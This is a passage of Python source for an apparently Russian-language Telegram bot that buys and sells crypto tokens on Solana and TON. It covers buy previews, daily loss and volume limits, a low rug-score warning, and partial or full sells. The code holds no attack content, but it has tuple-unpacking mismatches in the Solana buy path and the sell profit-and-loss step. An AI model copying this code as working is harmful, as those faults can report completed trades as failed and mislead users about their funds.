        STATE_DATA.setdefault(uid, {})["pending"] = "buy"
        await screen_wallets(cb.bot, uid, chat_id)
        return
    await show_token_amount(cb.bot, uid, chat_id, mint, state)

async def _ton_settle(bot, uid, chat_id, wid, mint, lamports, pid, sig, out_raw, b0, ex_id):
    def _poll():
        c = _conn()
        try:
            wa = c.execute("SELECT address FROM wallets WHERE id = ?", (wid,)).fetchone()
            addr = wa["address"]
            have = 0
            for _ in range(9):
                try:
                    have = TT.token_balance(addr, mint) - b0
                except Exception:
                    have = 0
                if have > 0:
                    break
                time.sleep(1.0)
            if have <= 0:
                c.execute("DELETE FROM positions WHERE id = ? AND status = 'pending'", (pid,))
                c.commit()
                return None
            try:
                dec = int(TT.token_meta(mint).get("decimals") or 9)
            except Exception:
                dec = 9
            if ex_id:
                row = c.execute("SELECT amount_raw, spent_lamports FROM positions WHERE id = ?",
                                (ex_id,)).fetchone()
                if row:
                    oa = int(row["amount_raw"] or 0) + have
                    osp = int(row["spent_lamports"] or 0) + int(lamports)
                    c.execute("UPDATE positions SET amount_raw = ?, amount_start = ?, spent_lamports = ?,"
                              " spent_start = ?, entry_price = ?, token_decimals = ? WHERE id = ?",
                              (oa, oa, osp, osp, Pos.entry_price(osp, oa, dec), dec, ex_id))
                    c.execute("DELETE FROM positions WHERE id = ?", (pid,))
                    c.commit()
                    return ex_id
            ep = Pos.entry_price(int(lamports), have, dec)
            c.execute("UPDATE positions SET amount_raw = ?, amount_start = ?, spent_start = ?,"
                      " entry_price = ?, token_decimals = ?, base_bal = ?, status = 'open'"
                      " WHERE id = ?", (have, have, int(lamports), ep, dec, b0, pid))
            c.commit()
            return pid
        finally:
            c.close()

    try:
        oid = await asyncio.to_thread(_poll)
    except Exception as e:
        await render(bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Не подтвердилось</b>\n<code>{str(e)[:160]}</code>", kb_back())
        return
    if not oid:
        await render(bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Жетоны не пришли</b>\n"
                     f"<a href=\"{_tx_url(sig)}\">транзакция</a>\n\n"
                     "<i>Своп ушёл, но баланс токена не вырос — позиция не открыта.</i>", kb_back())
        return
    STATE_DATA.setdefault(uid, {})["pos_id"] = oid
    _p, _c, _k = await ton_pos_card(uid, oid, sig)
    if _p:
        await render(bot, chat_id, uid, _c, _k, img=_p)
    else:
        await render(bot, chat_id, uid, _c, _k)


@dp.callback_query(F.data.startswith("a:"))
async def cb_amount(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    if cb.data == "a:x":
        await state.set_state(S.buy_amount)
        await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                     f"{em('set', '⚙️')} <b>Своя сумма</b>\n\nВведи в {unit_of(chain_of(cb.from_user.id))}, например <code>0.03</code>",
                     kb_cancel())
        return
    await preview_buy(cb.bot, cb.from_user.id, cb.message.chat.id, int(cb.data[2:]))

@dp.message(S.buy_amount, ~F.text.startswith("/"))
async def st_buy_amount(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    raw = (m.text or "").replace(",", ".").strip()
    try:
        sol = float(raw)
        if sol <= 0:
            raise ValueError
    except ValueError:
        await render(m.bot, m.chat.id, m.from_user.id,
                     f"{em('cross', '❌')} Нужно число больше нуля, например <code>0.03</code>.", kb_cancel())
        return
    await preview_buy(m.bot, m.from_user.id, m.chat.id, int(sol * LAMPORTS))

async def preview_buy(bot: Bot, uid: int, chat_id: int, lamports: int):
    data = STATE_DATA.get(uid, {})
    wid, mint, info = data.get("wid"), data.get("mint"), data.get("info") or {}
    if not mint:
        await screen_main(bot, uid, chat_id, "начни заново")
        return
    tchain = "ton" if TI.is_ton(mint) else "sol"
    if wid and await asyncio.to_thread(_wid_chain, wid) != tchain:
        wid = None
    if not wid:
        wid = await _wid_for(uid, tchain)
    if not wid:
        STATE_DATA.setdefault(uid, {}).update({"mint": mint, "lamports": lamports, "pending": "buy"})
        await screen_need_wallet(bot, uid, chat_id, "buy")
        return
    STATE_DATA.setdefault(uid, {})["wid"] = wid

    def work():
        c = _conn()
        try:
            w = own(c, uid, wid)
            cl = c.execute("SELECT * FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
            lim = _limits(c, cl["id"])
            return w, lim
        finally:
            c.close()

    try:
        w, lim = await asyncio.to_thread(work)
    except Exception as e:
        await render(bot, chat_id, uid, f"⛔️ {e}", kb_cancel())
        return

    chain = tchain
    unit = unit_of(chain)
    reserve = reserve_of(chain)
    if lamports > lim["max_position_lamports"]:
        await render(bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Выше лимита на сделку</b>\n{DIV}\n"
                     f"вводишь: <b>{sol_str(lamports / LAMPORTS)} {unit}</b>\n"
                     f"потолок: <b>{sol_str(lim['max_position_lamports'] / LAMPORTS)} {unit}</b>\n{DIV}\n"
                     "<i>подними потолок или уменьши сумму</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Поднять потолок", "set:max", "set", "success")],
                         [Btn("Лимиты", f"m:lim:{mint}", "set", "primary"),
                          Btn("Повторить", f"pb:{lamports}", "buy", "success")],
                         [Btn("Отмена", "m:main", "cross", "danger")]]))
        STATE_DATA.setdefault(uid, {})["max_retry"] = lamports
        STATE_DATA.setdefault(uid, {})["field_back"] = f"res:{mint}"
        return

    rpc = None
    if chain == "ton":
        try:
            _ha = await asyncio.to_thread(_ton_heal, w["address"])
            sol = await asyncio.to_thread(ton.balance, _ha)
        except Exception:
            sol = None
    else:
        rpc = solana_client.connect(cfg.rpc_url)
        try:
            sol = await asyncio.to_thread(solana_client.sol_balance, rpc, w["address"])
        except Exception:
            sol = None
    if sol is not None and lamports + reserve > int(sol * LAMPORTS) + 10_000:
        await render(bot, chat_id, uid,
                     f"{em('gas', '⛽️')} <b>Не хватает {unit} на газ</b>\n{DIV}\n"
                     f"на коше: <b>{sol_str(sol)} {unit}</b>\n"
                     f"нужно: <b>~{sol_str((lamports + reserve) / LAMPORTS)} {unit}</b>\n"
                     f"из них на сделку: <b>{sol_str(lamports / LAMPORTS)} {unit}</b>\n"
                     f"на газ: <b>{sol_str(reserve / LAMPORTS)} {unit}</b>\n{DIV}\n"
                     "<i>Газ — топливо сети, а не комиссия сервиса. Он нужен, чтобы своп дошёл "
                     "до пула, и возвращается на кошелёк после сделки: списываются только копейки "
                     "на перевод.</i>\n\n"
                     "<i>Пополни кошелёк и повтори — излишек вернётся через несколько секунд.</i>",
                     kb_cancel())
        return

    dec = int(info.get("decimals") or 9)
    sl = int(lim.get("slippage_bps") or 800)
    try:
        if chain == "ton":
            _vn = await asyncio.to_thread(TT._venue, mint)
            if _vn == "dedust":
                _pool = await asyncio.to_thread(TT.dedust_pool, mint)
                _raw = await asyncio.to_thread(TT._dd_quote, _pool, mint, "", lamports)
                out_tokens = _raw / (10 ** dec)
                impact = 0.0
                route = "dedust"
            elif _vn == "omni":
                out_tokens = await asyncio.to_thread(_omni_est, mint, lamports, dec)
                impact = 0.0
                route = "агрегатор"
                if out_tokens <= 0:
                    pv = await asyncio.to_thread(TT.quote_buy, mint, lamports, sl)
                    out_tokens = pv["ask_units"] / (10 ** dec)
                    route = "ston.fi"
            else:
                pv = await asyncio.to_thread(TT.quote_buy, mint, lamports, sl)
                out_tokens = pv["ask_units"] / (10 ** dec)
                impact = 0.0
                route = "ston.fi"
        else:
            pv = await asyncio.to_thread(P.buy_preview, rpc, mint, lamports, SLIP)
            out_tokens = pv["out_tokens"]
            impact = pv["price_impact_pct"]
            route = " > ".join(pv["hops"][:3])
    except Exception as e:
        await render(bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Маршрут не найден</b>\n<code>{str(e)[:140]}</code>",
                     kb_cancel())
        return

    STATE_DATA[uid] = {**data, "lamports": lamports}
    _sl = slip_set(lim, "ton" if TI.is_ton(mint) else "sol")
    if _sl <= 0:
        _sl = TT._slip(lamports)
    pair = info.get("pair") or {}
    sym = esc((pair.get("baseToken") or {}).get("symbol") or "токен")
    lines = [f"{em('buy', '🟢')} <b>Подтверждение</b>", DIV,
             f"<b>{sym}</b> · <code>{short(mint, 6)}</code>",
             f"цена: ${TI.price(pair.get('priceUsd'))} · mcap ${TI.compact(pair.get('marketCap') or 0)}",
             DIV,
             f"сумма: <b>{sol_str(lamports / LAMPORTS)} {unit}</b>",
             f"получишь: ~{out_tokens:.4f}",
             f"проскальзывание: до {_sl / 100:g}%",
             f"impact: {impact:.2f}%",
             "<i>газ: держи на коше запас TON — он вернётся после сделки</i>",
             f"маршрут: {route}",
             DIV,
             "<i>Дальше сделку защищают стоп-лосс и тейк-профит из настроек.</i>"]
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Купить", "buy:go", "buy", "success")],
        [Btn("Отмена", "m:main", "cross", "danger")]]))

_BUSY: dict[int, float] = {}


def kb_busy():
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Покупка идёт…", "buy:go", "buy", "success")]])


@dp.callback_query(F.data == "buy:go")
async def cb_buy_go(cb: CallbackQuery, state: FSMContext):
    uid, chat_id = cb.from_user.id, cb.message.chat.id
    data = STATE_DATA.get(uid, {})
    wid, mint, lamports = data.get("wid"), data.get("mint"), data.get("lamports")
    if not wid:
        wid = await _active_wid(uid)
        if wid:
            STATE_DATA.setdefault(uid, {})["wid"] = wid
    if mint and lamports and not wid:
        STATE_DATA.setdefault(uid, {}).update({"mint": mint, "lamports": lamports, "pending": "buy"})
        await cb.answer()
        await screen_need_wallet(cb.bot, uid, chat_id, "buy")
        return
    if not (wid and mint and lamports):
        await cb.answer("начни заново")
        await screen_main(cb.bot, uid, chat_id)
        return
    tchain = "ton" if TI.is_ton(mint) else "sol"
    if await asyncio.to_thread(_wid_chain, wid) != tchain:
        nwid = await _wid_for(uid, tchain)
        if not nwid:
            STATE_DATA.setdefault(uid, {}).update({"mint": mint, "lamports": lamports, "pending": "buy"})
            await cb.answer()
            await screen_need_wallet(cb.bot, uid, chat_id, "buy")
            return
        wid = nwid
        STATE_DATA.setdefault(uid, {})["wid"] = wid
    if _BUSY.get(uid):
        await cb.answer("уже покупаю…")
        return
    _BUSY[uid] = time.time()
    score = (data.get("info") or {}).get("rug") or {}
    sc = score.get("score_normalised")
    if sc is not None and float(sc) < 40 and not data.get("force"):
        STATE_DATA.setdefault(uid, {})["force"] = True
        await cb.answer()
        await render(cb.bot, chat_id, uid,
                     f"{em('cross','❌')} <b>Скоринг низкий: {float(sc):.0f}</b>\n{DIV}\n"
                     "Есть риск рага: права, ликвидность или концентрация.\n"
                     "<i>Всё равно покупаем?</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Купить всё равно", "buy:go", "buy", "success")],
                         [Btn("Отмена", "m:main", "cross", "danger")]]))
        _BUSY.pop(uid, None)
        return
    await cb.answer("покупаю…")
    await state.clear()

    _fr = ("⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏")
    _u = unit_of(chain_of(uid))
    _head = (f"<b>Покупка идёт</b>\n{DIV}\n<code>{mint}</code> · "
             f"{sol_str(lamports / LAMPORTS)} {_u}")

    def _wait_txt(i: int) -> str:
        return (f"{_fr[i % len(_fr)]} {_head}\n{DIV}\n"
                "<i>Подписываю и отправляю в сеть</i>\n"
                "<i>Обычно 2-5 секунд. Не жми Купить повторно</i>")

    _stop = asyncio.Event()

    async def _spin():
        i = 0
        while not _stop.is_set():
            await asyncio.sleep(1.6)
            if _stop.is_set():
                break
            i += 1
            try:
                await cb.message.edit_text(_wait_txt(i), reply_markup=kb_busy())
            except Exception:
                pass

    try:
        await cb.message.edit_text(_wait_txt(0), reply_markup=kb_busy())
    except Exception:
        pass
    _sp = asyncio.create_task(_spin())

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            lim = _limits(c, cl["id"])
            dl = lim.get("daily_loss_lamports") or 0
            if dl:
                loss = c.execute(
                    """SELECT COALESCE(-SUM(pnl_lamports), 0) FROM positions\n                       WHERE wallet_id IN (SELECT id FROM wallets WHERE client_id = ?)\n                         AND pnl_lamports < 0 AND date(closed_at) = date('now')""",
                    (cl["id"],)).fetchone()[0] or 0
                if loss >= dl:
                    raise RuntimeError(f"дневной стоп: {sol_str(loss / LAMPORTS)} из {sol_str(dl / LAMPORTS)} {unit_of(tchain)}")
            dv = lim.get("daily_volume_lamports") or 0
            if dv:
                used = c.execute(
                    "SELECT COALESCE(SUM(spent_lamports), 0) FROM positions"
                    " WHERE wallet_id IN (SELECT id FROM wallets WHERE client_id = ?)"
                    " AND date(opened_at) = date('now')",
                    (cl["id"],)).fetchone()[0] or 0
                if int(used) + int(lamports) > int(dv):
                    raise RuntimeError(
                        f"дневной лимит: вложено {sol_str(int(used) / LAMPORTS)} из "
                        f"{sol_str(int(dv) / LAMPORTS)} {unit_of(tchain)}")
            slip = slip_set(lim, tchain)
            if tchain == "ton":
                _ex = c.execute(
                    "SELECT id, amount_raw, spent_lamports FROM positions"
                    " WHERE wallet_id = ? AND mint = ? AND status = 'open'"
                    " ORDER BY id DESC LIMIT 1", (wid, mint)).fetchone()
                _pc = c.execute(
                    "INSERT INTO positions (wallet_id, mint, amount_raw, spent_lamports, entry_price, status)"
                    " VALUES (?,?,?,?,?,'pending')",
                    (wid, mint, 0, int(lamports), None))
                c.commit()
                _pid = _pc.lastrowid
                _b0 = 0
                try:
                    _wa = c.execute("SELECT address FROM wallets WHERE id = ?", (wid,)).fetchone()
                    _b0 = TT.token_balance(_wa["address"], mint)
                except Exception:
                    _b0 = 0
                try:
                    r = TT.buy(c, cfg, wid, mint, lamports, slip)
                except Exception:
                    c.execute("DELETE FROM positions WHERE id = ? AND status = 'pending'", (_pid,))
                    c.commit()
                    raise
                return ("ton:" + (r.get("hash") or r["wallet"]), int(r.get("out_raw") or 0),
                        _pid, _b0, int(_ex["id"]) if _ex is not None else 0)
            sig, q = T.buy(c, cfg, wid, mint, lamports, slip)
            return sig, int(q.get("outAmount", 0)), None
        finally:
            c.close()

    try:
        sig, out_raw, pid, _b0, _exid = await asyncio.to_thread(work)
        await asyncio.to_thread(set_chain, uid, tchain)
        out = out_raw / LAMPORTS
    except Exception as e:
        _em = str(e)
        _mm = re.search(r"мало TON:\s*([\d.]+),\s*нужно\s*([\d.]+)", _em)
        if _mm:
            await render(cb.bot, chat_id, uid,
                         f"{em('gas', '⛽️')} <b>Не хватает TON на газ</b>\n{DIV}\n"
                         f"на коше: <b>{_mm.group(1)} TON</b>\n"
                         f"нужно: <b>{_mm.group(2)} TON</b>\n{DIV}\n"
                         "<i>Газ — это топливо сети TON, а не комиссия сервиса. Он нужен, чтобы своп "
                         "дошёл до пула, и возвращается на кошелёк после сделки — списываются только "
                         "копейки на перевод.</i>\n\n"
                         "<i>Пример: берёшь токен на 0.03 TON — держи на коше минимум 0.25 TON. "
                         "Излишек вернётся через несколько секунд.</i>", kb_back())
            return
        if "дневной лимит" in _em or "дневной стоп" in _em:
            _f = "day" if "лимит" in _em else "loss"
            _ttl = "Дневной лимит" if _f == "day" else "Дневной стоп"
            STATE_DATA.setdefault(uid, {})["max_retry"] = lamports
            STATE_DATA.setdefault(uid, {})["field_back"] = f"res:{mint}"
            await render(cb.bot, chat_id, uid,
                         f"{em('cross', '❌')} <b>{_ttl}</b>\n<code>{_em[:180]}</code>",
                         InlineKeyboardMarkup(inline_keyboard=[
                             [Btn("Поднять лимит", f"set:{_f}", "set", "success")],
                             [Btn("Повторить", f"pb:{lamports}", "buy", "success"),
                              Btn("Лимиты", f"m:lim:{mint}", "set", "primary")],
                             [Btn("Назад", f"res:{mint}", "back", "primary")]]))
            return
        await render(cb.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Сделка не прошла</b>\n<code>{_em[:180]}</code>\n\n"
                     "<i>Частые причины: мало средств на газ, проскальзывание, маршрут развалился. "
                     "Повтори с другой суммой.</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Повторить", f"pb:{lamports}", "buy", "success"),
                          Btn("Лимиты", f"m:lim:{mint}", "set", "primary")],
                         [Btn("Назад", f"res:{mint}", "back", "primary"),
                          Btn("Меню", "m:main", "home", "primary")]]))
        return
    finally:
        _stop.set()
        _sp.cancel()
        _BUSY.pop(uid, None)

    STATE_DATA.pop(uid, None)
    if tchain == "ton" and str(sig).startswith("ton:"):
        await render(cb.bot, chat_id, uid,
                     f"{em('check', '✅')} <b>Отправлено</b>\n<code>{mint}</code>\n{DIV}\n"
                     f"потрачено: <b>{sol_str(lamports / LAMPORTS)} {unit_of(tchain)}</b>\n"
                     f"<a href=\"{_tx_url(sig)}\">транзакция</a>\n{DIV}\n"
                     "<i>Жду подтверждения сети — карточка появится сама.</i>", kb_busy())
        asyncio.create_task(_ton_settle(cb.bot, uid, chat_id, wid, mint, lamports,
                                        pid, sig, out_raw, _b0, _exid))
        return
    if sig == "paper":
        note = (f"{em('check', '✅')} <b>Куплено</b>\n<code>{mint}</code>\n{DIV}\n"
                f"потрачено: <b>{sol_str(lamports / LAMPORTS)} {unit_of(tchain)}</b>\n{DIV}\n"
                "<i>Спасибо, что торгуешь с нами. Ждём тебя в следующей сделке.</i>")
    else:
        if out:
            await asyncio.to_thread(credit_ref, uid, out)
        note = (f"{em('check', '✅')} <b>Куплено</b>\n<code>{mint}</code>\n{DIV}\n"
                f"получено: <b>{sol_str(out)} {unit_of(tchain)}</b>\n"
                f"потрачено: <b>{sol_str(lamports / LAMPORTS)} {unit_of(tchain)}</b>\n\n"
                f"<a href=\"{_tx_url(sig)}\">транзакция</a>\n{DIV}\n"
                "<i>Спасибо, что торгуешь с нами. Ждём тебя в следующей сделке.</i>")
    if tchain == "ton" and not pid:
        await render(cb.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Жетоны не пришли</b>\n"
                     f"<a href=\"{_tx_url(sig)}\">транзакция</a>\n\n"
                     "<i>Своп ушёл, но баланс токена не вырос — позиция не открыта.</i>", kb_back())
        return
    if tchain == "ton" and pid:
        STATE_DATA.setdefault(uid, {})["pos_id"] = pid
        _p, _c, _k = await ton_pos_card(uid, pid, sig)
        if _p:
            await render(cb.bot, chat_id, uid, _c, _k, img=_p)
        else:
            await render(cb.bot, chat_id, uid, _c, _k)
        return
    await screen_main(cb.bot, uid, chat_id, note)

    # ---------------------------------------------------------------- продажа
@dp.callback_query(F.data == "m:sell")
async def cb_sell(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await sell_list(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("sw:"))
async def cb_sell_wallet(cb: CallbackQuery):
    await cb.answer()
    await sell_list(cb.bot, cb.from_user.id, cb.message.chat.id, int(cb.data[3:]))

@dp.callback_query(F.data.startswith("sellpg:"))
async def cb_sellpg(cb: CallbackQuery):
    try:
        await cb.answer()
    except Exception:
        pass
    try:
        _, _p, _w = cb.data.split(":")
        _pg = int(_p)
        _wid = int(_w) or None
    except Exception:
        _pg, _wid = 0, None
    await sell_list(cb.bot, cb.from_user.id, cb.message.chat.id, _wid, _pg)

async def sell_list(bot: Bot, uid: int, chat_id: int, wid: int | None = None, page: int = 0):
    if not await has_wallet(uid):
        STATE_DATA.setdefault(uid, {})["pending"] = "sell"
        await screen_need_wallet(bot, uid, chat_id, "sell")
        return
    def work():
        c = _conn()
        try:
            rows = [dict(r) for r in _open_rows(c, uid)]
        finally:
            c.close()
        return [r for r in rows if wid is None or r["wallet_id"] == wid]

    rows = await asyncio.to_thread(work)
    if not rows:
        await render(bot, chat_id, uid,
                     f"{em('sell','🔴')} <b>Продажа</b>\n{DIV}\n"
                     "<i>открытых позиций нет</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Купить токен", "m:buy", "buy", "success")],
                         [Btn("Меню", "m:main", "home", "primary")]]))
        return

    _per = 8
    _pages = max(1, (len(rows) + _per - 1) // _per)
    page = max(0, min(page, _pages - 1))
    rows = rows[page * _per:(page + 1) * _per]
    rpc = solana_client.connect(cfg.rpc_url)
    lines = [f"{em('sell', '🔴')} <b>Продажа</b>", DIV, "<i>выбери позицию</i>", DIV]
    buttons = []

    def _pnls():
        from concurrent.futures import ThreadPoolExecutor
        def one(r):
            try:
                cur = Pos.current_price_ton(r)
                ent = float(r["entry_price"] or 0)
                if not ent:
                    ent = Pos.entry_price(r["spent_lamports"], r["amount_raw"],
                                          r["token_decimals"] or 9) or 0
                if cur > 0 and ent:
                    return (cur - ent) / ent * 100
                return None
            except Exception:
                return None
        with ThreadPoolExecutor(6) as ex:
            return list(ex.map(one, rows))

    def _draw(pnls):
        _l = [f"{em('sell', '🔴')} <b>Продажа</b>", DIV, "<i>выбери позицию</i>", DIV]
        _b = []
        for r, pnl in zip(rows, pnls):
            if pnl is None:
                _l.append(f"#{r['id']} <code>{short(r['mint'], 6)}</code>")
            else:
                _l.append(f"#{r['id']} <code>{short(r['mint'], 6)}</code> · <b>{pnl:+.2f}%</b>")
            _b.append([Btn(f"#{r['id']} {short(r['mint'], 4)}", f"p:{r['id']}", "sell", "danger")])
        if _pages > 1:
            _nav = []
            if page > 0:
                _nav.append(Btn("◀", "sellpg:%d:%d" % (page - 1, wid or 0), None, "primary"))
            _nav.append(Btn("%d/%d" % (page + 1, _pages), "sellpg:%d:%d" % (page, wid or 0), None, "primary"))
            if page < _pages - 1:
                _nav.append(Btn("▶", "sellpg:%d:%d" % (page + 1, wid or 0), None, "primary"))
            _b.append(_nav)
        _b.append([Btn("Меню", "m:main", "home", "primary")])
        return "\n".join(_l), InlineKeyboardMarkup(inline_keyboard=_b)

    try:
        _p0 = await asyncio.to_thread(_pnls)
    except Exception:
        _p0 = [None] * len(rows)
    _t0, _k0 = _draw(_p0)
    await render(bot, chat_id, uid, _t0, _k0)

@dp.callback_query(F.data.startswith("p:"))
async def cb_pick_pos(cb: CallbackQuery):
    uid = cb.from_user.id
    pid = int(cb.data[2:])
    await cb.answer()
    STATE_DATA.setdefault(uid, {})["pos_id"] = pid
    STATE_DATA.setdefault(uid, {}).pop("hold", None)
    ch = "sol"
    try:
        c = _conn()
        try:
            r = c.execute("SELECT w.chain FROM positions p JOIN wallets w ON w.id = p.wallet_id"
                          " WHERE p.id = ?", (pid,)).fetchone()
            ch = (r[0] if r else None) or "sol"
        finally:
            c.close()
    except Exception:
        ch = "sol"
    if ch != "ton":
        await render(cb.bot, cb.message.chat.id, uid,
                     f"{em('sell', '🔴')} <b>Позиция #{pid}</b>\n{DIV}\n<b>Сколько продаём?</b>\n"
                     "<i>частичный выход оставляет остаток под стоп и тейк</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("25%", "sp:25", "coin", "danger"), Btn("50%", "sp:50", "coin", "danger")],
                         [Btn("100%", "sp:100", "coin", "danger")],
                         [Btn("Своя доля", "sp:x", "set", "primary")],
                         [Btn("Отмена", "m:main", "cross", "primary")]]))
        return
    path, cap, kb = await ton_pos_card(uid, pid)
    if path:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb, img=path)
    else:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb)
    _auto_start(cb.bot, uid, cb.message.chat.id, pid)

async def do_sell(bot: Bot, uid: int, chat_id: int, pct: int, pid: int | None = None):
    pid = pid or STATE_DATA.get(uid, {}).get("pos_id") or await asyncio.to_thread(last_open_pid, uid)
    if not pid:
        await screen_main(bot, uid, chat_id, "начни заново")
        return
    try:
        await render(bot, chat_id, uid,
                     f"{em('sell', '🔴')} <b>продаю {pct}%</b>\n{DIV}\n"
                     "<i>собираю маршрут, подписываю, отправляю…</i>\n"
                     "<i>жди</i>")
    except Exception:
        pass

    def work():
        c = _conn()
        try:
            pos = c.execute("SELECT * FROM positions WHERE id = ? AND status = 'open'", (pid,)).fetchone()
            if pos is None:
                raise LookupError("позиция уже закрыта")
            own(c, uid, pos["wallet_id"])
            cl = c.execute("SELECT * FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
            slip = slip_set(_limits(c, cl["id"]), pos_chain(c, pos))
            if PAPER and (pos["wallet_id"] and chain_of(uid) != "ton"):
                out, pnl = T.paper_sell(c, cfg, pos["wallet_id"], pos["mint"], pct, slip, "manual")
                return "paper", out, pnl
            if chain_of(uid) == "ton":
                r = TT.sell_pct(c, cfg, pos["wallet_id"], pos["mint"], pct, slip)
                _raw = int(pos["amount_raw"] or 0)
                _sp = int(pos["spent_lamports"] or 0)
                if pct >= 100:
                    c.execute("UPDATE positions SET status = 'closed', closed_at = datetime('now'),"
                              " amount_raw = '0', pnl_lamports = ? - COALESCE(spent_lamports, 0)"
                              " WHERE id = ? AND status = 'open'",
                              (int(r.get("out_raw") or 0), pid))
                else:
                    c.execute("UPDATE positions SET amount_raw = ?, spent_lamports = ? WHERE id = ?",
                              (max(1, _raw * (100 - pct) // 100), max(1, _sp * (100 - pct) // 100), pid))
                c.commit()
                _h = r.get("hash") or r.get("wallet") or ""
                if isinstance(_h, dict):
                    _h = _h.get("addr") or _h.get("address") or ""
                return "ton:" + str(_h), int(r["out_raw"]) / LAMPORTS, 0
            res = T.sell(c, cfg, pos["wallet_id"], pos["mint"], pct, slip)
            sig, q, aw = res[0], res[1], res[2]
            return sig, int(q.get("outAmount", 0)) / LAMPORTS, aw
        finally:
            c.close()
    _err = None
    for _try in range(2):
        try:
            sig, out, extra = await asyncio.to_thread(work)
            _err = None
            break
        except Exception as e:
            _err = e
            _m = str(e).lower()
            if _try == 0 and any(k in _m for k in ("429", "rate", "timeout", "сеть", "http 5")):
                try:
                    await render(bot, chat_id, uid,
                                 "⏳ <b>сеть тормозит, повторяю</b>\n"
                                 "<i>%s</i>" % str(e)[:80].replace("<", "&lt;"))
                except Exception:
                    pass
                await asyncio.sleep(2.0)
                continue
            break
    if _err is not None:
        await render(bot, chat_id, uid,
                     f"{em('cross','❌')} <b>Продажа не прошла</b>\n<code>{str(_err)[:180]}</code>", kb_back())
        return

    if out:
        await asyncio.to_thread(credit_ref, uid, out)
        if sig != "paper" and chain_of(uid) == "ton":
            asyncio.create_task(_take_fee(uid, pid, out))

    def _pnl():
        c = _conn()
        try:
            row = c.execute("SELECT spent_lamports, spent_start, mint, COALESCE(pnl_lamports, 0)"
                            " FROM positions WHERE id = ?", (pid,)).fetchone()
            if row is None:
                return 0, 0, 0, ""
            _now = int(row["spent_lamports"] or 0)
            sold_part = _now if pct >= 100 else max(1, int(_now * pct / (100 - pct)))
            _st = int(row["spent_start"] or 0) or (_now + sold_part)
            _left = 0 if pct >= 100 else _now
            # при 100% pnl_lamports уже посчитан как выплата - вход
            if pct >= 100:
                _pn = int(row[3] or 0)
            else:
                _pn = int(row[3] or 0) + int(out * LAMPORTS) - sold_part
            c.execute("UPDATE positions SET pnl_lamports = ? WHERE id = ?", (_pn, pid))
            if pct >= 100:
                c.execute("UPDATE positions SET spent_lamports = 0 WHERE id = ?", (pid,))
            c.commit()
            return sold_part, _st, _pn, _left, row["mint"] or ""
        finally:
            c.close()
    spent, spent_total, pnl_total, spent_left, _m = await asyncio.to_thread(_pnl)
    _mb = _MBASE.get(pid)
    _got = out
    _mw = 0.0
    _mp = None
    if _mb and time.time() - _mb[0] < 120:
        try:
            _mw = float(_mb[1]["worth"])
            _mp = float(_mb[1]["pnl"])
        except Exception:
            _mw = 0.0
            _mp = None
    _cash = (_mw * pct / 100.0) if _mw > 0 else (_got / LAMPORTS)
    _rem = _cash * (100 - pct) / pct if pct < 100 else 0.0
    out_total = _cash + _rem
    res_pct = _mp if _mp is not None else (
        ((_got / LAMPORTS - spent_total) / spent_total * 100) if spent_total else 0.0)
    _pair = (STATE_DATA.get(uid, {}).get("info") or {}).get("pair") or {}
    _bt = _pair.get("baseToken") or {}
    _sym = _bt.get("symbol") or short(_m or "?", 6)
    _name = _bt.get("name") or _sym
    _img = (_pair.get("info") or {}).get("imageUrl") or ""
    card = ""
    if spent > 0:
        try:
            card = await asyncio.to_thread(
                CH.exit_png, pct, res_pct,
                spent_total / LAMPORTS, out_total, unit_of(chain_of(uid)), _sym, sig, _name, _img,
                float(_mb[1].get("entry_ton") or 0.0) if _mb else 0.0,
                float(_mb[1].get("px_ton") or 0.0) if _mb else 0.0)
        except Exception:
            card = ""
    _mk = ""
    if _mb and time.time() - _mb[0] < 120:
        try:
            _mk = "по рынку было: <b>%+.2f%%</b>\n" % _mb[1]["pnl"]
        except Exception:
            _mk = ""
    if sig == "paper":
        note = (f"{em('check','✅')} <b>Продано {pct}%</b>\n{DIV}\n"
                f"получено: <b>{sol_str(_got)} {unit_of(chain_of(uid))}</b>\n"
                f"результат: <b>{extra:+.2f}%</b>\n{_mk}{DIV}\n"
                "<i>Спасибо, что торгуешь с нами. Ждём тебя в следующей сделке.</i>")
    else:
        note = (f"{em('check','✅')} <b>Продано {pct}%</b>\n{DIV}\n"
                f"получено: <b>{sol_str(_got)} {unit_of(chain_of(uid))}</b>\n"
                f"итого: <b>{sol_str(out_total)} {unit_of(chain_of(uid))}</b> · <b>{res_pct:+.2f}%</b>\n"
                f"{_mk}\n"
                f"<a href=\"{_tx_url(sig)}\">транзакция</a>\n{DIV}\n"
                "<i>Спасибо, что торгуешь с нами. Ждём тебя в следующей сделке.</i>")
    STATE_DATA.setdefault(uid, {})["pos_id"] = pid
    if pct >= 100:
        _kb = InlineKeyboardMarkup(inline_keyboard=[
            [Btn("Меню", "m:main", "home", "primary")]])
    else:
        _kb = InlineKeyboardMarkup(inline_keyboard=[
            [Btn("К позиции", f"p:{pid}", "pos", "primary")],
            [Btn("Меню", "m:main", "home", "primary")]])
    if card:
        await render(bot, chat_id, uid, note, _kb, img=card)
    else:
        await render(bot, chat_id, uid, note, _kb)


@dp.message(F.photo | F.document)
